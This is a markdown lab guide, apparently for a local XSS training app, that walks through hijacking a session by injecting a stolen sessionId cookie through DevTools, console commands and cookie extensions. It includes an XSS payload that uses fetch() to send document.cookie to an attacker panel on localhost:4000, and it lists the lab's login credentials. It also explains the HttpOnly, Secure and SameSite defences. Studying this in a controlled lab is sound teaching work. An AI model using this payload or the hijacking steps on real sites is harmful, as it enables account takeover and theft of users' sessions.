# Manual Cookie Injection - Session Hijacking Guide

## Overview

Once you've stolen a `sessionId` cookie using XSS, you need to manually inject it into your browser to hijack the victim's session.

---

## Prerequisites

- You have successfully executed an XSS attack
- The stolen cookie is visible in the attacker panel (`http://localhost:4000/panel.html`)
- You have copied the `sessionId` value from the stolen cookie

---

## Method 1: Chrome/Edge (Application Tab)

### Step 1: Open DevTools
- Press `F12` or `Ctrl+Shift+I` (Windows/Linux)
- Or `Cmd+Option+I` (Mac)
- Or right-click anywhere → "Inspect"

### Step 2: Navigate to Application Tab
- Click on the "Application" tab in DevTools
- If you don't see it, click the `>>` icon and select "Application"

### Step 3: Open Cookies Section
- In the left sidebar, expand "Cookies"
- Click on `http://localhost:3000`

### Step 4: Add New Cookie
1. You'll see a table with existing cookies
2. Look for a `sessionId` cookie (if you're logged in)
3. **Option A:** If `sessionId` exists:
   - Double-click on the "Value" field
   - Delete the current value
   - Paste the stolen sessionId
   - Press Enter

4. **Option B:** If no `sessionId` exists:
   - Right-click in the cookie table area
   - Select "Add new cookie" or click the "+" icon at the top
   - Fill in:
     - **Name:** `sessionId`
     - **Value:** (paste stolen sessionId here)
     - **Domain:** `localhost`
     - **Path:** `/`
     - Leave other fields default

### Step 5: Verify and Reload
- Make sure the cookie is saved (check the table)
- Reload the page: `F5` or `Ctrl+R`
- You should now be logged in as the victim!

---

## Method 2: Firefox (Storage Tab)

### Step 1: Open DevTools
- Press `F12` or `Ctrl+Shift+I`
- Or right-click → "Inspect"

### Step 2: Navigate to Storage Tab
- Click on the "Storage" tab
- If you don't see it, click the `...` menu and enable it

### Step 3: Open Cookies Section
- In the left sidebar, expand "Cookies"
- Click on `http://localhost:3000`

### Step 4: Add/Edit Cookie
1. You'll see a table with cookie names and values
2. **Option A:** If `sessionId` exists:
   - Click on the row with `sessionId`
   - Double-click the "Value" field
   - Replace with stolen sessionId
   - Click outside or press Enter

3. **Option B:** If no `sessionId` exists:
   - Right-click in the table
   - Select "Add Item"
   - Enter:
     - **Name:** `sessionId`
     - **Value:** (stolen sessionId)
     - **Domain:** `localhost`
     - **Path:** `/`

### Step 5: Reload
- Press `F5` to reload
- Check if you're now logged in as the victim

---

## Method 3: JavaScript Console (Any Browser)

### Quick Method
1. Open DevTools (`F12`)
2. Go to "Console" tab
3. Paste this command:
   ```javascript
   document.cookie = "sessionId=PASTE_STOLEN_SESSION_ID_HERE; path=/; domain=localhost"
   ```
4. Replace `PASTE_STOLEN_SESSION_ID_HERE` with the actual stolen sessionId
5. Press Enter
6. Reload the page (`F5`)

### Example:
```javascript
document.cookie = "sessionId=a1b2c3d4-e5f6-7890-abcd-ef1234567890; path=/; domain=localhost"
```

---

## Method 4: Using Browser Extensions

### EditThisCookie (Chrome)
1. Install "EditThisCookie" extension
2. Click the extension icon
3. Find `sessionId` cookie or add new
4. Edit/add the value
5. Click checkmark to save
6. Reload page

### Cookie-Editor (Firefox)
1. Install "Cookie-Editor" extension
2. Click the extension icon
3. Find or add `sessionId`
4. Set the value to stolen sessionId
5. Save and reload

---

## Verification

After injecting the cookie, verify the hijacking worked:

1. **Check the header:**
   - Look for "Welcome, [username]!" at the top
   - It should show the victim's username, not yours

2. **Check Profile tab:**
   - Go to Profile section
   - You should see the victim's biography

3. **Check Users tab:**
   - You should see the users directory
   - Confirms you're authenticated

---

## Troubleshooting

### Cookie not persisting?
- Make sure Domain is set to `localhost` (not `http://localhost:3000`)
- Make sure Path is set to `/`
- Don't include `http://` in the domain

### Still showing wrong user?
- Clear all cookies for localhost
- Close the tab completely
- Open new incognito window
- Inject the cookie again
- Navigate to `http://localhost:3000`

### Page shows login screen?
- The stolen sessionId might be expired
- Steal a new cookie (victim must be actively logged in)
- Make sure you copied the ENTIRE sessionId (they're usually long UUIDs)

### Cookie injection doesn't work?
- Make sure the attacker server captured the correct format
- SessionId should look like: `a1b2c3d4-e5f6-7890-abcd-ef1234567890`
- Don't include `sessionId=` in the value, just the UUID part

---

## Security Note

This technique demonstrates why:
1. **HttpOnly cookies are critical** - If the cookie had `httpOnly: true`, JavaScript couldn't access it
2. **Secure cookies matter** - Production apps should use `Secure` flag for HTTPS
3. **SameSite attribute helps** - Prevents cookies from being sent in cross-site requests
4. **Session validation is important** - Apps should validate IP, User-Agent, etc.

---

## Example: Complete Session Hijacking Flow

```bash
# 1. Victim logs in (victim's browser)
Username: usuario
Password: pass123
# Cookie created: sessionId=abc-123-def-456

# 2. Victim views attacker's profile with XSS
# XSS payload executes: <img src=x onerror="fetch('http://localhost:4000/steal?c='+document.cookie)">

# 3. Attacker panel receives the cookie
# Attacker opens: http://localhost:4000/panel.html
# Sees: sessionId=abc-123-def-456

# 4. Attacker injects cookie
# Opens incognito: http://localhost:3000
# DevTools → Application → Cookies
# Add: sessionId = abc-123-def-456

# 5. Success!
# Reload page → Now logged in as "usuario"
```

---

## Practice Exercise

1. Login as `admin` (admin123)
2. Inject XSS in profile bio
3. Login as `usuario` (pass123) in another browser
4. View admin's profile (triggers XSS)
5. Copy stolen sessionId from attacker panel
6. Open third browser (incognito)
7. Manually inject the cookie
8. Verify you're logged in as `usuario`

**Goal:** Successfully hijack the session without knowing the password!

---

**Remember:** This is for educational purposes in a controlled lab environment. Never perform these techniques on real systems without explicit authorization.
